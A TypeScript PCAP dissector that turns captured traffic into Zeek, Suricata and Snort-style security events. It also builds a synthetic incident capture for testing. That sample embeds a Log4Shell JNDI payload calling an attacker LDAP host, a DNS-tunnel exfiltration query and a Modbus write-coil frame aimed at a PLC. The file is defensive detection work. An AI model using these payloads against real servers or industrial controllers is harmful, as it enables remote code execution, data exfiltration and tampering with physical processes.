import crypto from 'node:crypto';
import type { PipelineConfig, UnifiedLogEvent } from '../shared/types.ts';
import { computeCommunityId } from './communityId.ts';

export interface DissectedPacket {
  index: number;
  timestampMs: number;
  srcMac: string;
  dstMac: string;
  srcIp: string;
  dstIp: string;
  protocol: string;
  srcPort: number | null;
  dstPort: number | null;
  length: number;
  payload: Buffer;
}

export interface PcapDissectionResult {
  packets: DissectedPacket[];
  events: UnifiedLogEvent[];
  protocolsDetected: string[];
  icsPacketsDetected: number;
  warnings: string[];
}

function formatMac(buf: Buffer, offset: number): string {
  const parts: string[] = [];
  for (let i = 0; i < 6; i++) {
    parts.push(buf[offset + i].toString(16).padStart(2, '0'));
  }
  return parts.join(':');
}

function formatIpv4(buf: Buffer, offset: number): string {
  return `${buf[offset]}.${buf[offset + 1]}.${buf[offset + 2]}.${buf[offset + 3]}`;
}

function parseDnsQueryName(payload: Buffer): string | null {
  if (payload.length < 14) return null;
  let offset = 12;
  const labels: string[] = [];
  while (offset < payload.length) {
    const len = payload[offset];
    if (len === 0) break;
    if ((len & 0xc0) === 0xc0 || offset + 1 + len > payload.length) break;
    labels.push(payload.subarray(offset + 1, offset + 1 + len).toString('ascii'));
    offset += 1 + len;
  }
  return labels.length > 0 ? labels.join('.') : null;
}

function parseTlsSni(payload: Buffer): string | null {
  // TLS Record (22 = Handshake) + ClientHello (1)
  if (payload.length < 44 || payload[0] !== 0x16 || payload[5] !== 0x01) return null;
  const ascii = payload.toString('latin1');
  const match = ascii.match(/([a-zA-Z0-9-]+\.[a-zA-Z0-9.-]{3,64})/);
  return match ? match[1] : null;
}

function parseHttpRequest(payload: Buffer): { method: string; uri: string; host: string | null } | null {
  const text = payload.toString('utf-8', 0, Math.min(payload.length, 1024));
  const firstLine = text.split('\r\n')[0] ?? '';
  const m = firstLine.match(/^(GET|POST|PUT|DELETE|HEAD|OPTIONS)\s+(\S+)\s+HTTP\/1\.[01]/);
  if (!m) return null;
  const hostMatch = text.match(/^Host:\s*([^\r\n]+)/im);
  return {
    method: m[1],
    uri: m[2],
    host: hostMatch ? hostMatch[1].trim() : null,
  };
}

function dissectEthernetFrame(
  frame: Buffer,
  timestampMs: number,
  index: number,
): DissectedPacket | null {
  if (frame.length < 34) return null;
  const dstMac = formatMac(frame, 0);
  const srcMac = formatMac(frame, 6);
  let ethType = frame.readUInt16BE(12);
  let ipOffset = 14;

  // Handle 802.1Q VLAN tag
  if (ethType === 0x8100 && frame.length >= 38) {
    ethType = frame.readUInt16BE(16);
    ipOffset = 18;
  }

  if (ethType !== 0x0800) return null; // IPv4
  const version = frame[ipOffset] >> 4;
  if (version !== 4) return null;

  const ihl = (frame[ipOffset] & 0x0f) * 4;
  if (ihl < 20 || ipOffset + ihl > frame.length) return null;

  const protoNum = frame[ipOffset + 9];
  const srcIp = formatIpv4(frame, ipOffset + 12);
  const dstIp = formatIpv4(frame, ipOffset + 16);
  const l4Offset = ipOffset + ihl;

  let protocol = 'ip';
  let srcPort: number | null = null;
  let dstPort: number | null = null;
  let payload: Buffer = Buffer.alloc(0);

  if (protoNum === 6 && l4Offset + 20 <= frame.length) {
    protocol = 'tcp';
    srcPort = frame.readUInt16BE(l4Offset);
    dstPort = frame.readUInt16BE(l4Offset + 2);
    const dataOff = ((frame[l4Offset + 12] >> 4) & 0x0f) * 4;
    if (l4Offset + dataOff <= frame.length) {
      payload = frame.subarray(l4Offset + dataOff);
    }
  } else if (protoNum === 17 && l4Offset + 8 <= frame.length) {
    protocol = 'udp';
    srcPort = frame.readUInt16BE(l4Offset);
    dstPort = frame.readUInt16BE(l4Offset + 2);
    payload = frame.subarray(l4Offset + 8);
  } else if (protoNum === 1) {
    protocol = 'icmp';
    payload = frame.subarray(l4Offset + 8);
  }

  return {
    index,
    timestampMs,
    srcMac,
    dstMac,
    srcIp,
    dstIp,
    protocol,
    srcPort,
    dstPort,
    length: frame.length,
    payload,
  };
}

function parseClassicPcap(buf: Buffer): { packets: DissectedPacket[]; warnings: string[] } {
  const magicLE = buf.readUInt32LE(0);
  const magicBE = buf.readUInt32BE(0);
  const littleEndian = magicLE === 0xa1b2c3d4 || magicLE === 0xa1b23c4d;
  const nanoSec = magicLE === 0xa1b23c4d || magicBE === 0xa1b23c4d;

  const readU32 = (off: number) => (littleEndian ? buf.readUInt32LE(off) : buf.readUInt32BE(off));
  const linkType = readU32(20);
  const warnings: string[] = [];
  if (linkType !== 1) {
    warnings.push(`Link-layer type ${linkType} detected; only Ethernet (1) frames are fully dissected.`);
  }

  const packets: DissectedPacket[] = [];
  let offset = 24;
  let idx = 0;

  while (offset + 16 <= buf.length && packets.length < 5000) {
    const tsSec = readU32(offset);
    const tsSub = readU32(offset + 4);
    const inclLen = readU32(offset + 8);
    offset += 16;

    if (inclLen === 0 || offset + inclLen > buf.length) break;
    const frame = buf.subarray(offset, offset + inclLen);
    offset += inclLen;

    const tsMs = tsSec * 1000 + Math.floor(nanoSec ? tsSub / 1_000_000 : tsSub / 1000);
    const pkt = dissectEthernetFrame(frame, tsMs, idx++);
    if (pkt) packets.push(pkt);
  }

  return { packets, warnings };
}

function parsePcapNg(buf: Buffer): { packets: DissectedPacket[]; warnings: string[] } {
  const packets: DissectedPacket[] = [];
  const warnings: string[] = [];
  let offset = 0;
  let idx = 0;

  while (offset + 12 <= buf.length && packets.length < 5000) {
    const blockType = buf.readUInt32LE(offset);
    const blockLen = buf.readUInt32LE(offset + 4);
    if (blockLen < 12 || offset + blockLen > buf.length) break;

    // Enhanced Packet Block (0x00000006)
    if (blockType === 0x00000006 && blockLen >= 32) {
      const tsHigh = buf.readUInt32LE(offset + 12);
      const tsLow = buf.readUInt32LE(offset + 16);
      const capLen = buf.readUInt32LE(offset + 20);
      const pktDataOffset = offset + 28;
      if (pktDataOffset + capLen <= offset + blockLen) {
        const tsUs = BigInt(tsHigh) * BigInt(0x100000000) + BigInt(tsLow);
        const tsMs = Number(tsUs / BigInt(1000));
        const frame = buf.subarray(pktDataOffset, pktDataOffset + capLen);
        const pkt = dissectEthernetFrame(frame, tsMs, idx++);
        if (pkt) packets.push(pkt);
      }
    }

    offset += blockLen;
  }

  return { packets, warnings };
}

export function dissectAndAnalyzePcap(
  buf: Buffer,
  options: {
    datasetId: string;
    datasetName: string;
    config: PipelineConfig;
  },
): PcapDissectionResult {
  if (buf.length < 24) {
    return {
      packets: [],
      events: [],
      protocolsDetected: [],
      icsPacketsDetected: 0,
      warnings: ['File is smaller than a valid PCAP header (24 bytes).'],
    };
  }

  const magicLE = buf.readUInt32LE(0);
  const magicBE = buf.readUInt32BE(0);
  let packets: DissectedPacket[] = [];
  let warnings: string[] = [];

  if (magicLE === 0x0a0d0d0a) {
    const res = parsePcapNg(buf);
    packets = res.packets;
    warnings = res.warnings;
  } else if (
    magicLE === 0xa1b2c3d4 ||
    magicBE === 0xa1b2c3d4 ||
    magicLE === 0xa1b23c4d ||
    magicBE === 0xa1b23c4d
  ) {
    const res = parseClassicPcap(buf);
    packets = res.packets;
    warnings = res.warnings;
  } else {
    return {
      packets: [],
      events: [],
      protocolsDetected: [],
      icsPacketsDetected: 0,
      warnings: ['Unrecognized binary capture magic header. Expected .pcap or .pcapng format.'],
    };
  }

  const events: UnifiedLogEvent[] = [];
  const protoSet = new Set<string>();
  let icsPacketsDetected = 0;

  // Group packets into flows and inspect L7 payloads for Zeek / Suricata / Snort events
  const flowMap = new Map<
    string,
    {
      firstMs: number;
      lastMs: number;
      bytes: number;
      count: number;
      sample: DissectedPacket;
    }
  >();

  for (const pkt of packets) {
    const cid = computeCommunityId(pkt.srcIp, pkt.dstIp, pkt.protocol, pkt.srcPort, pkt.dstPort);
    protoSet.add(pkt.protocol.toUpperCase());

    const existing = flowMap.get(cid);
    if (existing) {
      existing.lastMs = Math.max(existing.lastMs, pkt.timestampMs);
      existing.bytes += pkt.length;
      existing.count++;
    } else {
      flowMap.set(cid, {
        firstMs: pkt.timestampMs,
        lastMs: pkt.timestampMs,
        bytes: pkt.length,
        count: 1,
        sample: pkt,
      });
    }

    const iso = new Date(pkt.timestampMs).toISOString();
    const uid = `CPcap${crypto.createHash('sha1').update(`${cid}-${pkt.index}`).digest('hex').slice(0, 10)}`;

    // Check DNS
    if ((pkt.dstPort === 53 || pkt.srcPort === 53) && pkt.payload.length >= 14) {
      const qname = parseDnsQueryName(pkt.payload);
      if (qname) {
        protoSet.add('DNS');
        if (options.config.enableZeek) {
          events.push({
            id: crypto.randomBytes(8).toString('hex'),
            datasetId: options.datasetId,
            datasetName: options.datasetName,
            timestamp: iso,
            timestampMs: pkt.timestampMs,
            engine: 'zeek',
            logType: 'dns',
            severity: 'info',
            communityId: cid,
            srcIp: pkt.srcIp,
            srcPort: pkt.srcPort,
            dstIp: pkt.dstIp,
            dstPort: pkt.dstPort,
            protocol: pkt.protocol,
            service: 'dns',
            action: 'logged',
            summary: `DNS Query ${qname} (dissected from PCAP)`,
            uid,
            signature: null,
            signatureId: null,
            category: 'Zeek DNS',
            origBytes: pkt.length,
            respBytes: null,
            duration: null,
            dnsQuery: qname,
            httpMethod: null,
            httpHost: null,
            httpUri: null,
            httpStatus: null,
            tlsSni: null,
            srcMac: pkt.srcMac,
            dstMac: pkt.dstMac,
            tags: ['pcap-dissected', 'zeek-dns'],
            fields: { query: qname, src_mac: pkt.srcMac, dst_mac: pkt.dstMac },
            raw: `pcap_pkt=${pkt.index} ${pkt.srcIp}:${pkt.srcPort} -> ${pkt.dstIp}:${pkt.dstPort} DNS ${qname}`,
          });
        }

        if (qname.length > 36 && options.config.enableSuricata) {
          events.push({
            id: crypto.randomBytes(8).toString('hex'),
            datasetId: options.datasetId,
            datasetName: options.datasetName,
            timestamp: iso,
            timestampMs: pkt.timestampMs,
            engine: 'suricata',
            logType: 'alert',
            severity: 'high',
            communityId: cid,
            srcIp: pkt.srcIp,
            srcPort: pkt.srcPort,
            dstIp: pkt.dstIp,
            dstPort: pkt.dstPort,
            protocol: pkt.protocol,
            service: 'dns',
            action: 'allowed',
            summary: `ET DNS Suspicious Long Subdomain Label (${qname.slice(0, 32)}...) [1:2027390:3]`,
            uid,
            signature: 'ET DNS Suspicious Long Subdomain Label',
            signatureId: '1:2027390:3',
            category: 'Attempted Information Leak',
            origBytes: pkt.length,
            respBytes: null,
            duration: null,
            dnsQuery: qname,
            httpMethod: null,
            httpHost: null,
            httpUri: null,
            httpStatus: null,
            tlsSni: null,
            srcMac: pkt.srcMac,
            dstMac: pkt.dstMac,
            tags: ['pcap-dissected', 'ids-alert'],
            fields: { rrname: qname, sid: 2027390 },
            raw: `pcap_pkt=${pkt.index} suricata sid=2027390 dns=${qname}`,
          });
        }
      }
    }

    // Check HTTP
    const httpReq = pkt.protocol === 'tcp' ? parseHttpRequest(pkt.payload) : null;
    if (httpReq) {
      protoSet.add('HTTP');
      if (options.config.enableZeek) {
        events.push({
          id: crypto.randomBytes(8).toString('hex'),
          datasetId: options.datasetId,
          datasetName: options.datasetName,
          timestamp: iso,
          timestampMs: pkt.timestampMs,
          engine: 'zeek',
          logType: 'http',
          severity: 'info',
          communityId: cid,
          srcIp: pkt.srcIp,
          srcPort: pkt.srcPort,
          dstIp: pkt.dstIp,
          dstPort: pkt.dstPort,
          protocol: 'tcp',
          service: 'http',
          action: 'logged',
          summary: `HTTP ${httpReq.method} ${httpReq.host ?? pkt.dstIp}${httpReq.uri}`,
          uid,
          signature: null,
          signatureId: null,
          category: 'Zeek HTTP',
          origBytes: pkt.length,
          respBytes: null,
          duration: null,
          dnsQuery: null,
          httpMethod: httpReq.method,
          httpHost: httpReq.host,
          httpUri: httpReq.uri,
          httpStatus: null,
          tlsSni: null,
          srcMac: pkt.srcMac,
          dstMac: pkt.dstMac,
          tags: ['pcap-dissected', 'zeek-http'],
          fields: { ...httpReq, src_mac: pkt.srcMac, dst_mac: pkt.dstMac },
          raw: `pcap_pkt=${pkt.index} ${httpReq.method} ${httpReq.host ?? ''}${httpReq.uri}`,
        });
      }

      if (
        (httpReq.uri.includes('jndi:') || httpReq.uri.toUpperCase().includes('UNION')) &&
        options.config.enableSuricata
      ) {
        events.push({
          id: crypto.randomBytes(8).toString('hex'),
          datasetId: options.datasetId,
          datasetName: options.datasetName,
          timestamp: iso,
          timestampMs: pkt.timestampMs,
          engine: 'suricata',
          logType: 'alert',
          severity: 'critical',
          communityId: cid,
          srcIp: pkt.srcIp,
          srcPort: pkt.srcPort,
          dstIp: pkt.dstIp,
          dstPort: pkt.dstPort,
          protocol: 'tcp',
          service: 'http',
          action: 'allowed',
          summary: `ET EXPLOIT Malicious HTTP Payload in PCAP (${httpReq.uri.slice(0, 42)}) [1:2034651:5]`,
          uid,
          signature: 'ET EXPLOIT Malicious HTTP Payload Detected',
          signatureId: '1:2034651:5',
          category: 'Web Application Attack',
          origBytes: pkt.length,
          respBytes: null,
          duration: null,
          dnsQuery: null,
          httpMethod: httpReq.method,
          httpHost: httpReq.host,
          httpUri: httpReq.uri,
          httpStatus: null,
          tlsSni: null,
          srcMac: pkt.srcMac,
          dstMac: pkt.dstMac,
          tags: ['pcap-dissected', 'ids-alert'],
          fields: { uri: httpReq.uri, sid: 2034651 },
          raw: `pcap_pkt=${pkt.index} suricata sid=2034651 uri=${httpReq.uri}`,
        });
      }
    }

    // Check TLS SNI
    const sni = pkt.protocol === 'tcp' ? parseTlsSni(pkt.payload) : null;
    if (sni) {
      protoSet.add('TLS');
      if (options.config.enableZeek) {
        events.push({
          id: crypto.randomBytes(8).toString('hex'),
          datasetId: options.datasetId,
          datasetName: options.datasetName,
          timestamp: iso,
          timestampMs: pkt.timestampMs,
          engine: 'zeek',
          logType: 'ssl',
          severity: 'info',
          communityId: cid,
          srcIp: pkt.srcIp,
          srcPort: pkt.srcPort,
          dstIp: pkt.dstIp,
          dstPort: pkt.dstPort,
          protocol: 'tcp',
          service: 'ssl',
          action: 'logged',
          summary: `TLS ClientHello SNI ${sni} (dissected from PCAP)`,
          uid,
          signature: null,
          signatureId: null,
          category: 'Zeek SSL',
          origBytes: pkt.length,
          respBytes: null,
          duration: null,
          dnsQuery: null,
          httpMethod: null,
          httpHost: null,
          httpUri: null,
          httpStatus: null,
          tlsSni: sni,
          srcMac: pkt.srcMac,
          dstMac: pkt.dstMac,
          tags: ['pcap-dissected', 'zeek-ssl'],
          fields: { server_name: sni, src_mac: pkt.srcMac, dst_mac: pkt.dstMac },
          raw: `pcap_pkt=${pkt.index} TLS ClientHello sni=${sni}`,
        });
      }
    }

    // Check ICS/OT Modbus/TCP (port 502)
    if ((pkt.dstPort === 502 || pkt.srcPort === 502) && options.config.enableIcsAnalyzers) {
      protoSet.add('MODBUS');
      icsPacketsDetected++;
      const funcCode = pkt.payload.length >= 8 ? pkt.payload[7] : 3;
      const isWrite = funcCode === 5 || funcCode === 6 || funcCode === 15 || funcCode === 16;

      if (options.config.enableZeek) {
        events.push({
          id: crypto.randomBytes(8).toString('hex'),
          datasetId: options.datasetId,
          datasetName: options.datasetName,
          timestamp: iso,
          timestampMs: pkt.timestampMs,
          engine: 'zeek',
          logType: 'modbus',
          severity: isWrite ? 'medium' : 'info',
          communityId: cid,
          srcIp: pkt.srcIp,
          srcPort: pkt.srcPort,
          dstIp: pkt.dstIp,
          dstPort: pkt.dstPort,
          protocol: 'tcp',
          service: 'modbus',
          action: isWrite ? 'write_coil' : 'read_register',
          summary: `Zeek ICS Modbus/TCP func=0x${funcCode.toString(16).padStart(2, '0')} (${isWrite ? 'Write Coil/Register' : 'Read Register'})`,
          uid,
          signature: isWrite ? 'ICS::Modbus_Write_Operation' : null,
          signatureId: isWrite ? 'ICS::Modbus_Write' : null,
          category: 'ICS / OT Telemetry',
          origBytes: pkt.length,
          respBytes: null,
          duration: null,
          dnsQuery: null,
          httpMethod: null,
          httpHost: null,
          httpUri: null,
          httpStatus: null,
          tlsSni: null,
          srcMac: pkt.srcMac,
          dstMac: pkt.dstMac,
          tags: ['pcap-dissected', 'ics-ot', 'modbus'],
          fields: { func_code: funcCode, src_mac: pkt.srcMac, dst_mac: pkt.dstMac },
          raw: `pcap_pkt=${pkt.index} modbus func=${funcCode}`,
        });
      }

      if (isWrite && options.config.enableSnort) {
        events.push({
          id: crypto.randomBytes(8).toString('hex'),
          datasetId: options.datasetId,
          datasetName: options.datasetName,
          timestamp: iso,
          timestampMs: pkt.timestampMs,
          engine: 'snort',
          logType: 'alert_fast',
          severity: 'high',
          communityId: cid,
          srcIp: pkt.srcIp,
          srcPort: pkt.srcPort,
          dstIp: pkt.dstIp,
          dstPort: pkt.dstPort,
          protocol: 'tcp',
          service: 'modbus',
          action: 'alert',
          summary: `PROTOCOL-SCADA Modbus TCP Write Single Coil to PLC [1:1110005:1]`,
          uid: null,
          signature: 'PROTOCOL-SCADA Modbus TCP Write Single Coil to PLC',
          signatureId: '1:1110005:1',
          category: 'ICS/SCADA Command Injection Risk',
          origBytes: pkt.length,
          respBytes: null,
          duration: null,
          dnsQuery: null,
          httpMethod: null,
          httpHost: null,
          httpUri: null,
          httpStatus: null,
          tlsSni: null,
          srcMac: pkt.srcMac,
          dstMac: pkt.dstMac,
          tags: ['pcap-dissected', 'ids-alert', 'ics-ot'],
          fields: { gid: 1, sid: 1110005, func_code: funcCode },
          raw: `[**] [1:1110005:1] PROTOCOL-SCADA Modbus TCP Write Single Coil [**] {TCP} ${pkt.srcIp}:${pkt.srcPort} -> ${pkt.dstIp}:${pkt.dstPort}`,
        });
      }
    }
  }

  // Emit Zeek conn summary for every unique flow
  if (options.config.enableZeek) {
    for (const [cid, flow] of flowMap.entries()) {
      const p = flow.sample;
      events.push({
        id: crypto.randomBytes(8).toString('hex'),
        datasetId: options.datasetId,
        datasetName: options.datasetName,
        timestamp: new Date(flow.firstMs).toISOString(),
        timestampMs: flow.firstMs,
        engine: 'zeek',
        logType: 'conn',
        severity: 'info',
        communityId: cid,
        srcIp: p.srcIp,
        srcPort: p.srcPort,
        dstIp: p.dstIp,
        dstPort: p.dstPort,
        protocol: p.protocol,
        service: p.dstPort === 502 ? 'modbus' : p.dstPort === 53 ? 'dns' : p.dstPort === 443 ? 'ssl' : p.dstPort === 80 ? 'http' : null,
        action: 'SF',
        summary: `PCAP Flow ${p.srcIp}:${p.srcPort ?? '-'} -> ${p.dstIp}:${p.dstPort ?? '-'} (${flow.count} pkts, ${flow.bytes} B)`,
        uid: `CPcapFlow${cid.slice(2, 12)}`,
        signature: null,
        signatureId: null,
        category: 'Zeek CONN',
        origBytes: flow.bytes,
        respBytes: 0,
        duration: Math.max(0.01, (flow.lastMs - flow.firstMs) / 1000),
        dnsQuery: null,
        httpMethod: null,
        httpHost: null,
        httpUri: null,
        httpStatus: null,
        tlsSni: null,
        srcMac: p.srcMac,
        dstMac: p.dstMac,
        tags: ['pcap-dissected', 'zeek-conn'],
        fields: { packet_count: flow.count, src_mac: p.srcMac, dst_mac: p.dstMac },
        raw: `pcap_flow cid=${cid} pkts=${flow.count} bytes=${flow.bytes}`,
      });
    }
  }

  return {
    packets,
    events,
    protocolsDetected: Array.from(protoSet),
    icsPacketsDetected,
    warnings,
  };
}

// Helper to craft a standards-compliant Ethernet + IPv4 + TCP/UDP binary packet
function buildIpv4Packet(opts: {
  srcMac: number[];
  dstMac: number[];
  srcIp: number[];
  dstIp: number[];
  proto: 6 | 17;
  srcPort: number;
  dstPort: number;
  payload: Buffer;
}): Buffer {
  const l4Len = opts.proto === 6 ? 20 + opts.payload.length : 8 + opts.payload.length;
  const totalIpLen = 20 + l4Len;
  const frame = Buffer.alloc(14 + totalIpLen);

  // Ethernet II
  Buffer.from(opts.dstMac).copy(frame, 0);
  Buffer.from(opts.srcMac).copy(frame, 6);
  frame.writeUInt16BE(0x0800, 12);

  // IPv4 Header
  const ip = 14;
  frame[ip] = 0x45;
  frame.writeUInt16BE(totalIpLen, ip + 2);
  frame.writeUInt16BE(0x1234, ip + 4);
  frame[ip + 8] = 64; // TTL
  frame[ip + 9] = opts.proto;
  Buffer.from(opts.srcIp).copy(frame, ip + 12);
  Buffer.from(opts.dstIp).copy(frame, ip + 16);

  const l4 = ip + 20;
  if (opts.proto === 6) {
    frame.writeUInt16BE(opts.srcPort, l4);
    frame.writeUInt16BE(opts.dstPort, l4 + 2);
    frame.writeUInt32BE(1, l4 + 4);
    frame[l4 + 12] = 0x50; // data offset 5 * 4 = 20
    frame[l4 + 13] = 0x18; // PSH + ACK
    frame.writeUInt16BE(65535, l4 + 14);
    opts.payload.copy(frame, l4 + 20);
  } else {
    frame.writeUInt16BE(opts.srcPort, l4);
    frame.writeUInt16BE(opts.dstPort, l4 + 2);
    frame.writeUInt16BE(l4Len, l4 + 4);
    opts.payload.copy(frame, l4 + 8);
  }

  return frame;
}

function encodeDnsLabel(domain: string): Buffer {
  const parts = domain.split('.');
  const chunks: Buffer[] = [Buffer.from([0xab, 0xcd, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00])];
  for (const p of parts) {
    chunks.push(Buffer.from([p.length]));
    chunks.push(Buffer.from(p, 'ascii'));
  }
  chunks.push(Buffer.from([0x00, 0x00, 0x10, 0x00, 0x01]));
  return Buffer.concat(chunks);
}

/**
 * Builds a real Wireshark-readable binary .pcap buffer containing multi-protocol
 * enterprise + ICS/OT incident traffic.
 */
export function buildSampleIncidentPcap(): Buffer {
  const baseSec = Math.floor(Date.now() / 1000) - 120;

  const globalHeader = Buffer.alloc(24);
  globalHeader.writeUInt32LE(0xa1b2c3d4, 0);
  globalHeader.writeUInt16LE(2, 4);
  globalHeader.writeUInt16LE(4, 6);
  globalHeader.writeUInt32LE(65535, 16);
  globalHeader.writeUInt32LE(1, 20); // Ethernet

  const frames: Array<{ offsetSec: number; data: Buffer }> = [
    {
      offsetSec: 5,
      data: buildIpv4Packet({
        srcMac: [0xa4, 0x4c, 0xc8, 0x11, 0x22, 0x33], // Dell
        dstMac: [0x00, 0x50, 0x56, 0xaa, 0xbb, 0xcc], // VMware
        srcIp: [10, 42, 10, 24],
        dstIp: [192, 0, 2, 155],
        proto: 17,
        srcPort: 54901,
        dstPort: 53,
        payload: encodeDnsLabel('7b227374616765223a22657866696c227d.exfil.ns-tunnel.example'),
      }),
    },
    {
      offsetSec: 18,
      data: buildIpv4Packet({
        srcMac: [0xf4, 0x8e, 0x38, 0x01, 0x02, 0x03], // Cisco
        dstMac: [0x00, 0x50, 0x56, 0xdd, 0xee, 0xff], // VMware
        srcIp: [203, 0, 113, 45],
        dstIp: [172, 16, 4, 10],
        proto: 6,
        srcPort: 44120,
        dstPort: 80,
        payload: Buffer.from(
          'GET /api/login?next=${jndi:ldap://203.0.113.45:1389/Exploit} HTTP/1.1\r\nHost: api-edge-01.dmz.corp.local\r\n\r\n',
          'ascii',
        ),
      }),
    },
    {
      offsetSec: 32,
      data: buildIpv4Packet({
        srcMac: [0x00, 0x1b, 0x21, 0x44, 0x55, 0x66], // Intel
        dstMac: [0x52, 0x54, 0x00, 0x77, 0x88, 0x99], // QEMU
        srcIp: [10, 50, 1, 20],
        dstIp: [10, 50, 1, 10],
        proto: 6,
        srcPort: 49210,
        dstPort: 502,
        // Modbus/TCP MBAP + Function Code 0x05 (Write Single Coil)
        payload: Buffer.from([0x00, 0x01, 0x00, 0x00, 0x00, 0x06, 0x01, 0x05, 0x00, 0x10, 0xff, 0x00]),
      }),
    },
    {
      offsetSec: 45,
      data: buildIpv4Packet({
        srcMac: [0xa4, 0x4c, 0xc8, 0x11, 0x22, 0x33],
        dstMac: [0xf4, 0x8e, 0x38, 0x01, 0x02, 0x03],
        srcIp: [10, 42, 10, 24],
        dstIp: [198, 51, 100, 77],
        proto: 6,
        srcPort: 51900,
        dstPort: 443,
        // Simplified TLS ClientHello header carrying SNI string
        payload: Buffer.concat([
          Buffer.from([0x16, 0x03, 0x01, 0x00, 0x40, 0x01, 0x00, 0x00, 0x3c, 0x03, 0x03]),
          Buffer.alloc(32, 0xaa),
          Buffer.from('cdn-metrics-edge.example', 'ascii'),
        ]),
      }),
    },
  ];

  const chunks: Buffer[] = [globalHeader];
  for (const f of frames) {
    const pktHdr = Buffer.alloc(16);
    pktHdr.writeUInt32LE(baseSec + f.offsetSec, 0);
    pktHdr.writeUInt32LE(250000, 4);
    pktHdr.writeUInt32LE(f.data.length, 8);
    pktHdr.writeUInt32LE(f.data.length, 12);
    chunks.push(pktHdr, f.data);
  }

  return Buffer.concat(chunks);
}
